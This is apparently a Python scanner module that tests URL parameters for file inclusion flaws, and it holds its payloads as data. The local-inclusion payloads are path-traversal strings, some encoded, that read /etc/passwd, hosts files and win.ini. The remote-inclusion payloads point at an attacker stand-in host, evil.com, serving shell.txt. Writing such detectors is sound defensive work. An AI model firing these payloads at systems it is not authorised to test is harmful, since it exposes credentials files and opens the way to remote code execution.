"""LFI/RFI Check - test URL parameters for file inclusion vulnerabilities."""

from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
import requests
from scanner.models import Finding, create_session

# LFI payloads targeting common OS files
LFI_PAYLOADS = [
    '../../../etc/passwd',
    '../../../../etc/passwd',
    '../../../../../etc/passwd',
    '....//....//....//etc/passwd',
    '../../../etc/hosts',
    '../../../../Windows/System32/drivers/etc/hosts',
    '..\\..\\..\\Windows\\win.ini',
    '....//....//....//etc/passwd%00',
    '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd',
]

# RFI payloads to test remote file inclusion
RFI_PAYLOADS = [
    'https://evil.com/shell.txt',
    'http://evil.com/shell.txt',
    '//evil.com/shell.txt',
]

LFI_INDICATORS = [
    'root:',            # /etc/passwd
    'bin/bash',         # /etc/passwd
    'localhost',        # /etc/hosts
    '127.0.0.1',        # /etc/hosts
    '[extensions]',     # win.ini
    'for 16-bit app',   # win.ini
]


def run(url, session, verbose=False):
    """Test URL parameters for LFI/RFI vulnerabilities."""
    findings = []

    parsed = urlparse(url)
    params = parse_qs(parsed.query)

    if not params:
        return findings

    tested_params = set()

    for param, values in params.items():
        # --- LFI testing ---
        for payload in LFI_PAYLOADS:
            if param in tested_params:
                break
            try:
                test_params = params.copy()
                test_params[param] = [payload]
                new_query = urlencode(test_params, doseq=True)
                test_url = urlunparse(parsed._replace(query=new_query))

                r = session.get(test_url, timeout=15)
                body = r.text

                if any(indicator in body for indicator in LFI_INDICATORS):
                    findings.append(Finding(
                        'CRITICAL',
                        f'Possible Local File Inclusion in parameter "{param}"',
                        f'The parameter "{param}" appears to include local file content. '
                        f'This can lead to sensitive file disclosure and RCE.',
                        f'Payload: {payload}\nURL: {test_url}',
                        'Avoid dynamic file inclusion. Use a whitelist of allowed files.'
                    ))
                    tested_params.add(param)
                    break
            except requests.RequestException:
                continue

        # --- RFI testing ---
        for payload in RFI_PAYLOADS:
            if param in tested_params:
                break
            try:
                test_params = params.copy()
                test_params[param] = [payload]
                new_query = urlencode(test_params, doseq=True)
                test_url = urlunparse(parsed._replace(query=new_query))

                r = session.get(test_url, timeout=15, allow_redirects=False)

                # Check if the server tried to fetch our external URL
                # (indicated by a connection timeout or unusual response to our controlled domain)
                body_lower = r.text.lower()
                if 'evil.com' in body_lower or 'shell.txt' in body_lower:
                    findings.append(Finding(
                        'CRITICAL',
                        f'Possible Remote File Inclusion in parameter "{param}"',
                        f'The parameter "{param}" reflects RFI payload content, '
                        f'indicating the server may include remote files.',
                        f'Payload: {payload}\nURL: {test_url}',
                        'Disable allow_url_include and allow_url_fopen. Use a whitelist approach.'
                    ))
                    tested_params.add(param)
                    break
            except requests.RequestException:
                continue

    return findings


def check_lfi_rfi(url, timeout=15):
    """Wrapper for vulnscanner.py entry point."""
    session = create_session()
    return run(url, session, verbose=False)
